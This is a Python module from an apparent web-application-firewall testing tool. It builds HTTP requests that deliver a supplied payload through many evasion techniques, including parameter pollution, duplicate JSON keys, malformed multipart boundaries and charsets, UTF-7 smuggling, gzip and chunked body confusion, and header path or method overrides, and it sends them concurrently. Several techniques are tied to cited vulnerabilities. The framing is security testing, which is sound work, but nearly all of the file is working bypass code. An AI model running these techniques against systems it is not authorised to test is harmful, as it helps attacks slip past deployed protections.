"""HTTP engine — build requests with payloads at various injection points
and send them concurrently with rate limiting and backoff.

An *injection point* (placeholder) is where in the request the payload is
placed. Supporting many points matters: a WAF may inspect the query string
but not a JSON body, or the body but not a header.
"""
from __future__ import annotations

import asyncio
import base64
import gzip
import json
import quopri
import time
from dataclasses import dataclass, field
from typing import Dict, List, Optional
from urllib.parse import urlencode, urlsplit, urlunsplit

import httpx

INJECTION_POINTS = [
    "query",       # ?param=PAYLOAD
    "body_form",   # application/x-www-form-urlencoded body
    "body_json",   # application/json body {param: PAYLOAD}
    "header",      # custom header value
    "useragent",   # User-Agent header
    "cookie",      # Cookie value
    "path",        # appended to URL path
    # --- API-shaped injection points ---
    "json_nested", # deeply-nested JSON {data:{attributes:{param: PAYLOAD}}}
    "json_array",  # JSON array value {param: [PAYLOAD]}
    "json_key",    # PAYLOAD as a JSON *key* {PAYLOAD: "x"}
    "xml_body",    # application/xml body with PAYLOAD in an element
    "soap_body",   # SOAP envelope (text/xml) with PAYLOAD in an element
    "graphql",     # GraphQL POST, PAYLOAD inside a query argument
    "multipart",   # multipart/form-data field value
    # --- Parser-discrepancy injection points (2026 research) ---
    "query_hpp",        # HTTP Parameter Pollution: PAYLOAD split across 2 occurrences of `param`
    "json_dupkey",      # JSON body with a duplicate key: decoy value, then PAYLOAD
    "multipart_charset", # multipart part with an exotic charset (CVE-2026-21876)
    "body_gzip",        # gzip-Content-Encoded JSON body (Content-Encoding confusion)
    # --- Trust-boundary / path-override bypasses (any reverse-proxy stack) ---
    "header_x_original_url",   # literal path stays benign; PAYLOAD rides in X-Original-URL
    "header_x_rewrite_url",    # same idea, X-Rewrite-URL
    "header_x_forwarded_host", # PAYLOAD as the claimed original Host (vhost/routing confusion)
    # --- Original synthesis (unverified hypotheses, not disclosed techniques — see
    # docs/RESEARCH_AND_ROADMAP.md §11) ---
    "body_gzip_mismatch",     # claims Content-Encoding: gzip but body is plain (not actually gzipped)
    "header_method_override", # literal GET; X-HTTP-Method-Override/X-Method-Override claims POST
    # --- WAF Manis / "Break the Wall from Bottom" (IEEE S&P 2024, DOI
    # 10.1109/SP54263.2024.00129) protocol-level evasion taxonomy ---
    "header_dup_content_type",        # two conflicting Content-Type headers on one request
    "content_type_variant",           # non-standard MIME subtype (application/x-a-json) around a JSON body
    "multipart_boundary_rfc2231",     # RFC 2231 extended-parameter-encoded boundary (boundary*=us-ascii''...)
    "body_quoted_printable",          # Content-Transfer-Encoding: quoted-printable body
    "body_charset_utf7_urlencoded",   # charset=utf-7 smuggled x-www-form-urlencoded body
    # --- Twelfth-pass (2026-12-30) findings, grounded in named CVEs/issues ---
    "multipart_filename_rfc2231",  # CVE-2026-104269/GHSA-5pww-8rfg-9crf: filename*= not checked
    "multipart_crlf_nonfile",      # CVE-2026-52747: CRLF in a non-file multipart field value
    "header_websocket_upgrade",    # WebSocket-passthrough bypass (caddy-waf maintainer issue, Dec 2026)
    "query_hpp_triple",            # HPP, more aggressive 3-way split (Ethiack 2026 mechanism)
    # --- Thirteenth-pass /deep-research findings (2026-12-30) ---
    "body_chunked",                   # CVE-2026-129869 (SamWaf): chunked Transfer-Encoding skips body inspection
    "multipart_boundary_trailing",    # WAFFLED-inspired: boundary parameter with trailing garbage/whitespace
    "multipart_lf_only",              # WAFFLED-inspired: bare LF (no CR) as the multipart line terminator
    "multipart_content_disposition_dup",  # WAFFLED-inspired: two Content-Disposition headers on one part
    "json_unicode_escape_key",        # WAFFLED-inspired: JSON object key written as \\uXXXX escapes
]

# Injection points that represent API traffic (used by --api convenience flag).
API_POINTS = ["body_json", "json_nested", "json_array", "json_key",
              "xml_body", "soap_body", "graphql", "multipart", "json_dupkey",
              "multipart_charset", "body_gzip", "body_gzip_mismatch",
              "header_dup_content_type", "content_type_variant",
              "multipart_boundary_rfc2231", "body_quoted_printable",
              "body_charset_utf7_urlencoded",
              "multipart_filename_rfc2231", "multipart_crlf_nonfile",
              "body_chunked", "multipart_boundary_trailing", "multipart_lf_only",
              "multipart_content_disposition_dup", "json_unicode_escape_key"]


@dataclass
class ResponseRecord:
    status: Optional[int]
    body_len: int
    body_snippet: str
    elapsed_ms: float
    reset: bool = False          # connection reset / refused
    error: Optional[str] = None  # transport error description
    headers: Dict[str, str] = field(default_factory=dict)


class _ChunkedBody:
    """A reusable (re-iterable) body for httpx: passing an *iterable* as
    ``content=`` makes httpx send a real `Transfer-Encoding: chunked` body
    and OMIT `Content-Length` entirely (verified against httpx directly —
    unlike passing raw bytes, which always gets an auto-computed
    Content-Length even alongside a manually-set Transfer-Encoding header).
    A plain generator would be exhausted after one send and silently send
    an empty body on Engine's retry path; implementing `__iter__` as a
    method (not consuming `self`) means each `iter(content)` call — once
    per send attempt — gets a fresh, complete iterator instead."""

    def __init__(self, data: bytes):
        self._data = data

    def __iter__(self):
        yield self._data


def _force_utf7(s: str, chars: str = "<>\"'&;") -> str:
    """Shift-encode just the given characters as UTF-7 (RFC 2152), leaving
    everything else as plain ASCII. Needed because CPython's built-in utf-7
    codec treats all printable ASCII (including '<'/'>') as "direct" and
    passes them through unchanged, which would defeat the charset-smuggling
    technique this exists for: a WAF doing a literal byte-level scan for
    e.g. "<script" needs those characters actually shift-encoded
    (+ADw-script+AD4-) to miss it, while a backend that decodes the
    declared charset=utf-7 reconstitutes the original payload."""
    out = []
    for ch in s:
        if ch in chars:
            b = ch.encode("utf-16-be")
            b64 = base64.b64encode(b).decode("ascii").rstrip("=")
            out.append(f"+{b64}-")
        else:
            out.append(ch)
    return "".join(out)


def build_request(
    method: str,
    url: str,
    payload: str,
    point: str,
    param: str = "q",
    base_headers: Optional[Dict[str, str]] = None,
):
    """Return kwargs for ``httpx.AsyncClient.request`` with *payload* injected."""
    headers = dict(base_headers or {})
    content = None
    data = None
    json_body = None
    parts = urlsplit(url)

    if point == "query":
        q = parts.query
        inject = urlencode({param: payload})
        new_q = f"{q}&{inject}" if q else inject
        url = urlunsplit((parts.scheme, parts.netloc, parts.path, new_q, parts.fragment))
    elif point == "body_form":
        method = "POST" if method == "GET" else method
        data = {param: payload}
    elif point == "body_json":
        method = "POST" if method == "GET" else method
        json_body = {param: payload}
    elif point == "header":
        headers["X-WAF-Test"] = payload
    elif point == "useragent":
        headers["User-Agent"] = payload
    elif point == "cookie":
        headers["Cookie"] = f"{param}={payload}"
    elif point == "path":
        new_path = parts.path.rstrip("/") + "/" + payload
        url = urlunsplit((parts.scheme, parts.netloc, new_path, parts.query, parts.fragment))
    # --- API-shaped points ---
    elif point == "json_nested":
        method = "POST" if method == "GET" else method
        json_body = {"data": {"attributes": {param: payload}}}
    elif point == "json_array":
        method = "POST" if method == "GET" else method
        json_body = {param: [payload]}
    elif point == "json_key":
        method = "POST" if method == "GET" else method
        json_body = {payload: "x"}
    elif point == "xml_body":
        method = "POST" if method == "GET" else method
        content = ('<?xml version="1.0" encoding="UTF-8"?>'
                   f"<root><{param}>{payload}</{param}></root>").encode("utf-8")
        headers.setdefault("Content-Type", "application/xml")
    elif point == "soap_body":
        method = "POST" if method == "GET" else method
        content = (
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">'
            f"<soap:Body><{param}>{payload}</{param}></soap:Body></soap:Envelope>"
        ).encode("utf-8")
        headers.setdefault("Content-Type", "text/xml; charset=utf-8")
        headers.setdefault("SOAPAction", '""')
    elif point == "graphql":
        method = "POST" if method == "GET" else method
        # Inject into a query argument; escape quotes/backslashes for GraphQL.
        esc = payload.replace("\\", "\\\\").replace('"', '\\"')
        json_body = {"query": f'{{ {param}(input: "{esc}") {{ __typename }} }}',
                     "variables": {}}
    elif point == "multipart":
        method = "POST" if method == "GET" else method
        # files= makes httpx send multipart/form-data
        return {"method": method, "url": url, "headers": headers,
                "files": {param: (None, payload)}}
    elif point == "query_hpp":
        # HTTP Parameter Pollution: split the payload across TWO occurrences
        # of the same query parameter. A front-end WAF that inspects each
        # occurrence in isolation never sees the complete payload, while
        # ASP.NET (comma-joins), Node/Express & PHP (arrays), and others
        # reassemble duplicate params very differently server-side. 2026
        # research measured bypass rates climbing from ~18% to ~71% as HPP
        # splitting got more aggressive against managed rulesets (AWS, F5,
        # Cyber Security Cloud) — see docs/RESEARCH_AND_ROADMAP.md §9.1.
        mid = max(1, len(payload) // 2)
        half1, half2 = payload[:mid], payload[mid:]
        q = parts.query
        inject = urlencode([(param, half1), (param, half2)])
        new_q = f"{q}&{inject}" if q else inject
        url = urlunsplit((parts.scheme, parts.netloc, parts.path, new_q, parts.fragment))
    elif point == "json_dupkey":
        # JSON parser-discrepancy bypass (WAFFLED, arXiv:2503.10846): a JSON
        # body with the SAME key twice — a harmless decoy value first, the
        # real payload second. A WAF's JSON parser and the backend's parser
        # often disagree about which occurrence wins (first-wins vs.
        # last-wins), so the WAF may validate the decoy while the backend
        # actually receives the payload.
        method = "POST" if method == "GET" else method
        esc = payload.replace("\\", "\\\\").replace('"', '\\"').replace("\n", "\\n")
        content = ('{"%s": "ok", "%s": "%s"}' % (param, param, esc)).encode("utf-8")
        headers.setdefault("Content-Type", "application/json")
    elif point == "multipart_charset":
        # Multipart charset-confusion (CVE-2026-21876): ModSecurity CRS rule
        # 922110 checks the charset declared in EACH multipart part's own
        # Content-Type header, but a capture-variable bug let a part declare
        # a non-whitelisted charset (e.g. UTF-7) and slip through anyway —
        # fixed in CRS 4.22.0/3.3.8. Whether patched or not, "does this WAF
        # validate charset on every part, not just the first" is worth
        # re-testing on any WAF. Built raw (not via httpx's multipart
        # helper) so the per-part Content-Type is exactly what's on the wire.
        method = "POST" if method == "GET" else method
        boundary = "----waftestBoundaryCharset"
        body = (
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="{param}"\r\n'
            f"Content-Type: text/plain; charset=utf-7\r\n\r\n"
            f"{payload}\r\n"
            f"--{boundary}--\r\n"
        ).encode("utf-8", errors="backslashreplace")
        content = body
        headers["Content-Type"] = f"multipart/form-data; boundary={boundary}"
    elif point == "body_gzip":
        # Content-Encoding confusion (Bishop Fox's Imperva Cloud WAF
        # finding): a WAF that inspects the request body as received,
        # without transparently decompressing a gzip-Content-Encoded body,
        # never sees the plaintext payload — while any backend/CDN that
        # DOES decompress Content-Encoding transparently (the norm) receives
        # it in full. Most WAFs handle this correctly today; worth
        # re-verifying on any specific deployment regardless.
        method = "POST" if method == "GET" else method
        content = gzip.compress(json.dumps({param: payload}).encode("utf-8"))
        headers["Content-Encoding"] = "gzip"
        headers.setdefault("Content-Type", "application/json")
    elif point in ("header_x_original_url", "header_x_rewrite_url"):
        # Path-override bypass (Orange Tsai's path-normalization/parser-
        # confusion lineage; PortSwigger's documented X-Original-URL /
        # X-Rewrite-URL technique): many frameworks and reverse-proxy
        # middlewares honor one of these headers to internally re-route the
        # request, but a front-end WAF that only inspects the literal
        # request-line path never sees the real target. The visible path
        # stays benign ("/"); the payload (as a path) travels in the header.
        header_name = "X-Original-URL" if point == "header_x_original_url" else "X-Rewrite-URL"
        headers[header_name] = "/" + payload.lstrip("/")
    elif point == "header_x_forwarded_host":
        # Host-header / virtual-host confusion (OWASP WSTG, PortSwigger):
        # some stacks route or apply security decisions based on a claimed
        # "original" Host from X-Forwarded-Host rather than re-validating
        # it, while a WAF's Host-based rule only ever looks at the real
        # Host header (unchanged here).
        headers["X-Forwarded-Host"] = payload
    elif point == "body_gzip_mismatch":
        # ORIGINAL SYNTHESIS — unverified hypothesis, not a disclosed
        # technique (see docs/RESEARCH_AND_ROADMAP.md §11). Extends the
        # documented Imperva real-gzip bypass (§9.8/`body_gzip`): here the
        # header LIES. We declare Content-Encoding: gzip but send plain,
        # un-compressed bytes. If a WAF tries to gzip-decompress before
        # inspecting and treats a decompression failure as fail-open (pass
        # the body through un-inspected rather than blocking it outright),
        # that creates the same blind spot as the real-gzip case without
        # the WAF needing to mis-handle anything actually valid.
        method = "POST" if method == "GET" else method
        content = json.dumps({param: payload}).encode("utf-8")  # deliberately NOT gzipped
        headers["Content-Encoding"] = "gzip"
        headers.setdefault("Content-Type", "application/json")
    elif point == "header_method_override":
        # ORIGINAL SYNTHESIS — unverified hypothesis, not a disclosed
        # technique. Many WAF rule sets apply body-inspection rules mainly
        # to methods conventionally expected to carry state-changing
        # payloads (POST/PUT/PATCH/DELETE), skipping or lightly inspecting
        # GET bodies as a performance assumption — while widely-deployed
        # method-override middleware (common in Rails/Node/API-gateway
        # stacks: X-HTTP-Method-Override, X-Method-Override, or a `_method`
        # form field) lets the backend treat a literal GET as a POST.
        # Hypothesis: send the request as a literal GET (light/no body
        # inspection) while the override header makes the backend process
        # it as a state-changing POST.
        headers["X-HTTP-Method-Override"] = "POST"
        headers["X-Method-Override"] = "POST"
        method = "GET"
        content = json.dumps({param: payload}).encode("utf-8")
        headers.setdefault("Content-Type", "application/json")
    elif point == "header_dup_content_type":
        # WAF Manis / "Break the Wall from Bottom" (IEEE S&P 2024, Wang et
        # al., DOI 10.1109/SP54263.2024.00129) — "Parameter Type Confusion"
        # root cause, "Multiple Content-Type Headers" example. Two
        # conflicting Content-Type headers on one request: a WAF that reads
        # only one of them (first or last) may select a different body
        # parser than the backend framework does, inspecting a different
        # view of the body than what's actually processed.
        method = "POST" if method == "GET" else method
        content = json.dumps({param: payload}).encode("utf-8")
        headers.pop("Content-Type", None)
        header_items = list(headers.items()) + [
            ("Content-Type", "text/plain"),
            ("Content-Type", "application/json"),
        ]
        headers = header_items  # list of tuples: lets a literal duplicate through
    elif point == "content_type_variant":
        # WAF Manis "Parameter Type Confusion" root cause, "Content-Type
        # Variant" example: a non-standard MIME subtype around an otherwise
        # normal JSON body. A WAF that content-type-sniffs strictly on
        # "application/json" may fall back to no/weaker body inspection,
        # while many backend frameworks parse the body as JSON regardless
        # of the exact subtype string.
        method = "POST" if method == "GET" else method
        content = json.dumps({param: payload}).encode("utf-8")
        headers["Content-Type"] = "application/x-a-json"
    elif point == "multipart_boundary_rfc2231":
        # WAF Manis "RFC Support Gap" root cause, "RFC 2231 Support"
        # example: the paper reports this bypassed Huawei Cloud WAF. The
        # multipart boundary parameter is declared using RFC 2231 extended
        # parameter encoding (boundary*=charset'lang'value) instead of the
        # plain boundary=value form. A WAF parser that only recognizes the
        # plain form fails to locate the real boundary (and so never finds
        # the parts to inspect), while a backend multipart parser that
        # implements RFC 2231 decodes it correctly.
        method = "POST" if method == "GET" else method
        boundary = "waftestRFC2231Boundary"
        content = (
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="{param}"\r\n\r\n'
            f"{payload}\r\n"
            f"--{boundary}--\r\n"
        ).encode("utf-8", errors="backslashreplace")
        headers["Content-Type"] = f"multipart/form-data; boundary*=us-ascii''{boundary}"
    elif point == "body_quoted_printable":
        # WAF Manis "RFC Support Gap" root cause, "Deprecated
        # Content-Transfer-Encoding Header" example: the paper reports this
        # bypassed Google Cloud Armor, Fortinet, and Azure. The body is
        # encoded as quoted-printable (a transfer encoding meant for email
        # MIME, now rarely used over HTTP) with the matching header set. A
        # WAF that inspects the raw (still-encoded) bytes never sees the
        # decoded payload, while a backend that honors the declared
        # Content-Transfer-Encoding decodes it before use. Note: quoted-
        # printable only escapes '=' itself and non-ASCII/control bytes —
        # it leaves plain ASCII (including "<script>") untouched, so its
        # practical payload-hiding value is for substrings containing '='
        # (e.g. SQLi's "1=1"), not arbitrary tag-based payloads.
        method = "POST" if method == "GET" else method
        raw = json.dumps({param: payload}).encode("utf-8")
        content = quopri.encodestring(raw)
        headers["Content-Transfer-Encoding"] = "quoted-printable"
        headers.setdefault("Content-Type", "application/json")
    elif point == "body_charset_utf7_urlencoded":
        # WAF Manis "RFC Support Gap" root cause, "Charset Support" example:
        # the paper reports this bypassed Microsoft Azure WAF against a
        # Django backend. Unlike `multipart_charset` (a multipart part
        # declaring charset=utf-7), this is a plain
        # application/x-www-form-urlencoded body with charset=utf-7
        # declared, and the dangerous characters shift-encoded per RFC 2152
        # (see _force_utf7) so a WAF's literal byte scan for e.g.
        # "<script" never matches, while a backend that decodes the
        # declared charset reconstitutes the original payload.
        method = "POST" if method == "GET" else method
        smuggled = _force_utf7(payload)
        content = f"{param}={smuggled}".encode("ascii", errors="replace")
        headers["Content-Type"] = "application/x-www-form-urlencoded; charset=utf-7"
    elif point == "multipart_filename_rfc2231":
        # CVE-2026-104269 / GHSA-5pww-8rfg-9crf: OWASP CRS's multipart handling
        # checks a part's Content-Disposition `filename=` parameter but not the
        # RFC 2231 extended form `filename*=` (used for non-ASCII/encoded
        # filenames). A Go/Python/Node/Java backend that *does* honor
        # `filename*=` (per RFC 6266/2231) can save a file under a dangerous
        # name CRS never inspected — PHP backends are NOT affected (don't
        # claim this against a PHP target). The payload here plays the role
        # of the dangerous filename a WAF should have caught via `filename=`.
        method = "POST" if method == "GET" else method
        boundary = "waftestRFC2231Filename"
        safe_name = payload.replace('"', "").replace("\r", "").replace("\n", "")
        content = (
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="{param}"; '
            f"filename*=UTF-8''{safe_name}\r\n"
            f"Content-Type: application/octet-stream\r\n\r\n"
            f"harmless file content\r\n"
            f"--{boundary}--\r\n"
        ).encode("utf-8", errors="backslashreplace")
        headers["Content-Type"] = f"multipart/form-data; boundary={boundary}"
    elif point == "multipart_crlf_nonfile":
        # CVE-2026-52747: a ModSecurity/CRS multipart parser strips CRLF
        # bytes from a NON-FILE field's value before inspection, while many
        # backend multipart parsers (which don't strip it) see the value
        # unchanged. Embeds a literal CRLF inside the payload, inside an
        # ordinary (no filename=) form field, built raw so the CRLF reaches
        # the wire exactly as written rather than being re-encoded by
        # httpx's own multipart helper.
        method = "POST" if method == "GET" else method
        boundary = "waftestCRLFNonFile"
        split = max(1, len(payload) // 2)
        smuggled_value = payload[:split] + "\r\n" + payload[split:]
        content = (
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="{param}"\r\n\r\n'
            f"{smuggled_value}\r\n"
            f"--{boundary}--\r\n"
        ).encode("utf-8", errors="backslashreplace")
        headers["Content-Type"] = f"multipart/form-data; boundary={boundary}"
    elif point == "header_websocket_upgrade":
        # WebSocket-passthrough bypass: an ordinary (non-WebSocket) request
        # carries Connection: Upgrade / Upgrade: websocket headers, which some
        # reverse-proxy/WAF stacks treat as a protocol-upgrade handshake and
        # wave through with little or no body inspection, even though the
        # server never actually upgrades the connection and processes the
        # request (and its payload) normally. Source: a caddy-waf
        # maintainer's own Dec 2026 GitHub issue — see
        # docs/RESEARCH_AND_ROADMAP.md §18. The payload rides in the query
        # string so it still reaches an ordinary handler either way.
        headers["Connection"] = "Upgrade"
        headers["Upgrade"] = "websocket"
        headers.setdefault("Sec-WebSocket-Version", "13")
        headers.setdefault("Sec-WebSocket-Key", "d2FmdGVzdC1wcm9iZS1rZXk=")
        q = parts.query
        inject = urlencode({param: payload})
        new_q = f"{q}&{inject}" if q else inject
        url = urlunsplit((parts.scheme, parts.netloc, parts.path, new_q, parts.fragment))
    elif point == "query_hpp_triple":
        # HTTP Parameter Pollution, pushed further than `query_hpp`: the same
        # 2026 research (docs/RESEARCH_AND_ROADMAP.md §9.1/§18) found bypass
        # rates climbing as the split got MORE aggressive (three-way ASP.NET-
        # style comma-join reassembly scenarios specifically) — each of the
        # three fragments alone looks even less suspicious to a per-occurrence
        # WAF inspection than a two-way split does.
        n = 3
        step = max(1, (len(payload) + n - 1) // n)
        fragments = [payload[i:i + step] for i in range(0, len(payload), step)] or [""]
        q = parts.query
        inject = urlencode([(param, frag) for frag in fragments])
        new_q = f"{q}&{inject}" if q else inject
        url = urlunsplit((parts.scheme, parts.netloc, parts.path, new_q, parts.fragment))
    elif point == "body_chunked":
        # CVE-2026-129869 (SamWaf, CWE-807, CVSS 6.9): WafEngine.ServeHTTP
        # unconditionally skips inspecting a request body that uses chunked
        # Transfer-Encoding (or is >=2048 bytes), letting it reach the
        # backend uninspected. Cross-vendor corroboration found in the same
        # research pass: AWS WAF's documented body-inspection cutoff above
        # 8 KiB, GCP Cloud Armor's historical fixed 8 KiB inspection cap,
        # and Oracle Cloud WAF's explicit oversized-body allow/block policy
        # choice — see docs/RESEARCH_AND_ROADMAP.md §20. Distinct from the
        # existing `--oversize` transforms (which change body SIZE, sent
        # with an ordinary Content-Length): this forces the TRANSFER-
        # ENCODING mechanism itself, via `_ChunkedBody` — verified against
        # httpx directly that passing an iterable as `content=` makes it
        # send a real `Transfer-Encoding: chunked` body and OMIT
        # Content-Length entirely, exactly the signal the disclosed bug
        # skips inspection on.
        method = "POST" if method == "GET" else method
        content = _ChunkedBody(json.dumps({param: payload}).encode("utf-8"))
        headers.setdefault("Content-Type", "application/json")
    elif point == "multipart_boundary_trailing":
        # ORIGINAL SYNTHESIS, inspired by (not a reproduction of) WAFFLED's
        # (ACSAC 2025, arXiv:2503.10846) "boundary delimiter manipulation"
        # category — the research pass that found this paper only named
        # the technique CLASS, not its literal grammar rule, so this is
        # this project's own interpretation, not a quoted test case from
        # the paper — see docs/RESEARCH_AND_ROADMAP.md §20. RFC 2046 says a
        # QUOTED boundary value, trailing whitespace included, IS the
        # boundary string; declares it with trailing whitespace INSIDE the
        # quotes ("realboundary "), while the body's actual `--realboundary`
        # delimiter lines omit that whitespace. A parser that trims
        # whitespace before comparing (common, lenient) still finds the
        # parts; one that requires an exact match against the padded
        # declared value does not, and may fail open.
        method = "POST" if method == "GET" else method
        boundary = "waftestBoundaryTrailing"
        body = (
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="{param}"\r\n\r\n'
            f"{payload}\r\n"
            f"--{boundary}--\r\n"
        ).encode("utf-8", errors="backslashreplace")
        content = body
        headers["Content-Type"] = f'multipart/form-data; boundary="{boundary} "'
    elif point == "multipart_lf_only":
        # ORIGINAL SYNTHESIS, inspired by WAFFLED's "linefeed removal"
        # category (same caveat as above — this is this project's own
        # interpretation of the named class, not the paper's literal test
        # case). RFC 2046 multipart line endings are CRLF; this builds the
        # body using bare LF instead. A parser strict about CRLF can fail
        # to locate the part boundaries/headers at all with only LF
        # present (and may then fail open, letting the body through
        # un-inspected), while several lenient multipart parsers (notably
        # Python's own `email`/`cgi` modules, and some Go/Node libraries)
        # accept bare LF as a line terminator.
        method = "POST" if method == "GET" else method
        boundary = "waftestBoundaryLFOnly"
        body = (
            f"--{boundary}\n"
            f'Content-Disposition: form-data; name="{param}"\n\n'
            f"{payload}\n"
            f"--{boundary}--\n"
        ).encode("utf-8", errors="backslashreplace")
        content = body
        headers["Content-Type"] = f"multipart/form-data; boundary={boundary}"
    elif point == "multipart_content_disposition_dup":
        # ORIGINAL SYNTHESIS, inspired by WAFFLED's "Content-Disposition
        # disruption" category (same caveat as above). TWO
        # Content-Disposition headers on the SAME part, with different
        # `name=` values — a parser that honors the FIRST occurrence binds
        # one field name, one that honors the LAST binds another; if the
        # WAF and the backend disagree about which wins, the WAF may
        # inspect/allow based on a different field name than the one the
        # backend actually assigns the payload to.
        method = "POST" if method == "GET" else method
        boundary = "waftestBoundaryDupCD"
        decoy_name = f"{param}_decoy"
        body = (
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="{decoy_name}"\r\n'
            f'Content-Disposition: form-data; name="{param}"\r\n\r\n'
            f"{payload}\r\n"
            f"--{boundary}--\r\n"
        ).encode("utf-8", errors="backslashreplace")
        content = body
        headers["Content-Type"] = f"multipart/form-data; boundary={boundary}"
    elif point == "json_unicode_escape_key":
        # ORIGINAL SYNTHESIS, inspired by WAFFLED's JSON-parsing-
        # discrepancy category (same caveat as above). The field name
        # PAYLOAD rides in as a JSON object key written ENTIRELY as
        # `\uXXXX` escapes — not just the non-ASCII characters
        # `json.dumps` would normally escape, every character — rather
        # than literal text. A WAF's lightweight/regex-based JSON
        # key-name scanner may never fully unescape `\u` sequences in a
        # KEY position and so never recognizes the key as the sensitive
        # field name it's inspecting for, while any RFC 8259-compliant
        # backend JSON parser (the norm) decodes `\u` escapes in keys
        # identically to values.
        method = "POST" if method == "GET" else method
        esc_parts = []
        for ch in payload:
            cp = ord(ch)
            if cp > 0xFFFF:  # encode as a UTF-16 surrogate pair, same as JSON requires
                cp -= 0x10000
                esc_parts.append(f"\\u{0xD800 + (cp >> 10):04x}\\u{0xDC00 + (cp & 0x3FF):04x}")
            else:
                esc_parts.append(f"\\u{cp:04x}")
        esc_key = "".join(esc_parts)
        content = ('{"%s": "x"}' % esc_key).encode("utf-8")
        headers.setdefault("Content-Type", "application/json")
    else:
        raise ValueError(f"unknown injection point: {point!r}")

    kwargs = {"method": method, "url": url, "headers": headers}
    if data is not None:
        kwargs["data"] = data
    if json_body is not None:
        kwargs["json"] = json_body
    if content is not None:
        kwargs["content"] = content
    return kwargs


class Engine:
    """Concurrent request sender with a worker cap and inter-request delay."""

    def __init__(
        self,
        workers: int = 8,
        timeout: float = 15.0,
        rate_delay: float = 0.0,
        verify_tls: bool = True,
        retries: int = 1,
        proxy: Optional[str] = None,
        snippet_len: int = 400,
    ):
        self.workers = workers
        self.timeout = timeout
        self.rate_delay = rate_delay
        self.verify_tls = verify_tls
        self.retries = retries
        self.proxy = proxy
        self.snippet_len = snippet_len
        # Sync primitives are created lazily and re-bound to whichever event
        # loop is running, so one Engine can be reused across several
        # asyncio.run() calls (e.g. calibrate -> score -> bypass in `scan`).
        self._sem: Optional[asyncio.Semaphore] = None
        self._lock: Optional[asyncio.Lock] = None
        self._loop = None
        self._last = 0.0

    def _primitives(self):
        loop = asyncio.get_running_loop()
        if self._loop is not loop or self._sem is None or self._lock is None:
            self._sem = asyncio.Semaphore(self.workers)
            self._lock = asyncio.Lock()
            self._loop = loop
            self._last = 0.0
        return self._sem, self._lock

    async def _throttle(self, lock: asyncio.Lock) -> None:
        if self.rate_delay <= 0:
            return
        async with lock:
            now = time.monotonic()
            wait = self._last + self.rate_delay - now
            if wait > 0:
                await asyncio.sleep(wait)
            self._last = time.monotonic()

    async def send(self, client: httpx.AsyncClient, **req) -> ResponseRecord:
        sem, lock = self._primitives()
        async with sem:
            await self._throttle(lock)
            attempt = 0
            while True:
                attempt += 1
                start = time.monotonic()
                try:
                    r = await client.request(timeout=self.timeout, **req)
                    body = r.text or ""
                    return ResponseRecord(
                        status=r.status_code,
                        body_len=len(body),
                        body_snippet=body[: self.snippet_len],
                        elapsed_ms=(time.monotonic() - start) * 1000,
                        headers={k.lower(): v for k, v in r.headers.items()},
                    )
                except (httpx.ConnectError, httpx.ReadError, httpx.RemoteProtocolError) as e:
                    if attempt <= self.retries:
                        await asyncio.sleep(0.2 * attempt)
                        continue
                    return ResponseRecord(
                        status=None, body_len=0, body_snippet="",
                        elapsed_ms=(time.monotonic() - start) * 1000,
                        reset=True, error=f"{type(e).__name__}: {e}",
                    )
                except httpx.HTTPError as e:
                    if attempt <= self.retries:
                        await asyncio.sleep(0.2 * attempt)
                        continue
                    return ResponseRecord(
                        status=None, body_len=0, body_snippet="",
                        elapsed_ms=(time.monotonic() - start) * 1000,
                        error=f"{type(e).__name__}: {e}",
                    )

    def client(self, base_headers: Optional[Dict[str, str]] = None) -> httpx.AsyncClient:
        return httpx.AsyncClient(
            verify=self.verify_tls,
            follow_redirects=False,
            proxy=self.proxy,
            headers=base_headers or {},
            limits=httpx.Limits(max_connections=self.workers * 2),
        )
